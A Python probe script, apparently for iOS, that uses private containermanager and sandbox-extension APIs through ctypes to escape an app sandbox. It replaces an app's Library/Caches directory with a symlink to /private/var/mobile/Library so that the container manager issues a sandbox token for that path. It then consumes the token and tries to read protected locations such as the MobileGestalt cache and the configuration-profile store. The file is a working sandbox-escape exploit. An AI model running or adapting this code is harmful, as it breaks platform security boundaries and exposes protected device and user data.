#!/usr/bin/env python3
"""mg_probe.py v3.3 — direct run, safe ranges only (class 0-11, part 0-4)"""
import ctypes, errno, os, sys

LIB = "/private/var/mobile/Library"
CF  = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/ConfigurationFiles"
CF2 = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

xpc.xpc_array_create.restype        = ctypes.c_void_p
xpc.xpc_array_create.argtypes       = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype       = ctypes.c_void_p
xpc.xpc_string_create.argtypes      = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes            = [ctypes.c_void_p]

cm.container_query_create.restype                 = ctypes.c_void_p
cm.container_query_create.argtypes                = []
cm.container_query_set_class.argtypes             = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.argtypes                 = [ctypes.c_void_p]


def q(klass, groups=None, part=None, flags=None):
    qq = cm.container_query_create()
    if not qq:
        return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if groups is not None:
        arr = xpc.xpc_array_create(None, 0)
        for g in groups:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    if p is None:
        path = None
    elif isinstance(p, bytes):
        path = p.decode(errors="replace")
    else:
        path = ctypes.string_at(p).decode(errors="replace")
    tok = None
    if t:
        try:
            tok = ctypes.string_at(t).decode(errors="replace")
        finally:
            libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None


print("=" * 60, flush=True)
print("v3.3 — direct run, safe ranges (class 0-11, part 0-4)", flush=True)
print("=" * 60, flush=True)

print("\n[diag]", flush=True)
print("  python: %s" % ".".join(str(x) for x in sys.version_info[:3]), flush=True)
print("  sys.executable: %r" % sys.executable, flush=True)
print("  PATH: %r" % os.environ.get("PATH", "(none)"), flush=True)
print("  cwd: %s" % os.getcwd(), flush=True)
print("  uid: %d" % os.getuid(), flush=True)

print("\n[1] baseline stat", flush=True)
for p, lbl in [(LIB, "LIB"), (CF, "CF"), (CF2, "CF2")]:
    try:
        st = os.stat(p)
        print("  OK  %-6s size=%d dir=%s" % (lbl, st.st_size, os.path.isdir(p)), flush=True)
    except OSError as e:
        print("  ERR %-6s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

print("\n[2] class 0-11 no group (v2 proven safe)", flush=True)
app_cls = app_path = None
for k in range(0, 12):
    p, t, e = q(k)
    tl = len(t) if t else 0
    tag = ""
    if p and "/Data/Application/" in p:
        tag = " <-- APP_DATA"
    elif p and "/Shared/AppGroup/" in p:
        tag = " (APP_GROUP)"
    print("  class=%2d tok=%d %s %s%s" % (k, tl, p, e or "", tag), flush=True)
    if p and "/Data/Application/" in p and app_cls is None:
        app_cls, app_path = k, p

print("\n[3] class 7 + group.libterm + part 0-4 + flags", flush=True)
print("  (v1 proved class 7 + group + part 3 works)", flush=True)
for part in range(0, 5):
    for flags in [0x900000001, 0x8100000000, 0x900000000, 0x800000000]:
        p, t, e = q(7, groups=["group.libterm"], part=part, flags=flags)
        tl = len(t) if t else 0
        print("  part=%d flags=%s tok=%d %s" % (part, hex(flags), tl, p or ""), flush=True)

print("\n[4] symlink trick (safe params)", flush=True)
tok = None
if app_path:
    caches = app_path + "/Library/Caches"
    bak = caches + ".probe_bak"
    os.makedirs(os.path.dirname(caches), exist_ok=True)
    if os.path.lexists(bak):
        os.unlink(bak)
    if os.path.islink(caches):
        os.unlink(caches)
    if not os.path.exists(caches):
        os.makedirs(caches)
    try:
        os.rename(caches, bak)
        os.symlink(LIB, caches)
        print("  symlink: %s -> %s" % (caches, LIB), flush=True)
        for part in [0, 1, 2, 3, 4]:
            for flags in [0x8100000000, 0x900000001]:
                p, t, e = q(7, groups=["group.libterm"], part=part, flags=flags)
                tl = len(t) if t else 0
                tp = [x for x in (t or "").split(";") if x.startswith("/")]
                match = any(LIB in x for x in tp)
                if tl > 0 or match:
                    print("  part=%d flags=%s tok=%d paths=%s%s" % (
                        part, hex(flags), tl, tp[:1], " <-- MATCH" if match else ""), flush=True)
                if match:
                    tok = t
                    break
            if tok:
                break
    finally:
        if os.path.islink(caches):
            os.unlink(caches)
        if os.path.lexists(bak):
            os.rename(bak, caches)
        print("  restored", flush=True)
else:
    print("  no APP_DATA found, skip", flush=True)

print("\n[5] consume + read/write tests", flush=True)
if tok:
    h = libc.sandbox_extension_consume(tok.encode())
    print("  consume -> handle=%d" % h, flush=True)
    if h >= 0:
        for p, lbl in [(LIB, "LIB"), (LIB + "/Caches", "LIB/Caches"),
                       (LIB + "/Preferences", "LIB/Preferences"),
                       (CF, "CF"), (CF2, "CF2")]:
            try:
                with open(p, "rb") as f:
                    f.read(1)
                print("  READ OK  %s" % lbl, flush=True)
            except OSError as e:
                print("  READ ERR %s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
        libc.sandbox_extension_release(h)
        print("  released %d" % h, flush=True)
else:
    print("  no token to consume", flush=True)

print("\n=== DONE ===", flush=True)